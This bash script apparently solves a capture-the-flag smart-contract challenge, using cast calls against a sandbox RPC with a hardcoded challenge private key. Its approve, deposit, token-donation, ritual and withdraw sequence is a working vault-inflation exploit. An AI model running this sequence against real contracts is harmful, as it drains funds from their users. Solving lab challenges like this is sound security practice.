#!/bin/bash
set -e
RPC="http://challenges.1pc.tf:31123/30e71ab9-41e6-46c6-8afb-910f4676837e"
KEY="d2887bd87e1c5965069d21ac317a6da9590fb14ec5186981dc72f1b6878bcd96"
SETUP="0x5735f40a1e73C85c86327608b06BF1049a03AC92"
WALLET="0xe60F098785F56c6cceA19452624995Ab91424ba5"
ESSENCE=$(cast call $SETUP "essence()(address)" --rpc-url $RPC)
NEXUS=$(cast call $SETUP "nexus()(address)" --rpc-url $RPC)
cast send $ESSENCE "approve(address,uint256)" $NEXUS $(cast max-uint) \
 --rpc-url $RPC --private-key $KEY


cast send $NEXUS "attune(uint256)" 1 \
 --rpc-url $RPC --private-key $KEY
DONATE_AMOUNT=$(cast to-wei 6001)
cast send $ESSENCE "transfer(address,uint256)" $NEXUS $DONATE_AMOUNT \
 --rpc-url $RPC --private-key $KEY
cast send $SETUP "conductRituals()" \
 --rpc-url $RPC --private-key $KEY
cast send $NEXUS "dissolve(uint256,address)" 1 $WALLET \
 --rpc-url $RPC --private-key $KEY
FINAL=$(cast call $ESSENCE "balanceOf(address)(uint256)" $WALLET --rpc-url $RPC)
echo "Final Balance: $(cast from-wei $FINAL) ether"
cast call $SETUP "isSolved()(bool)" --rpc-url $RPC
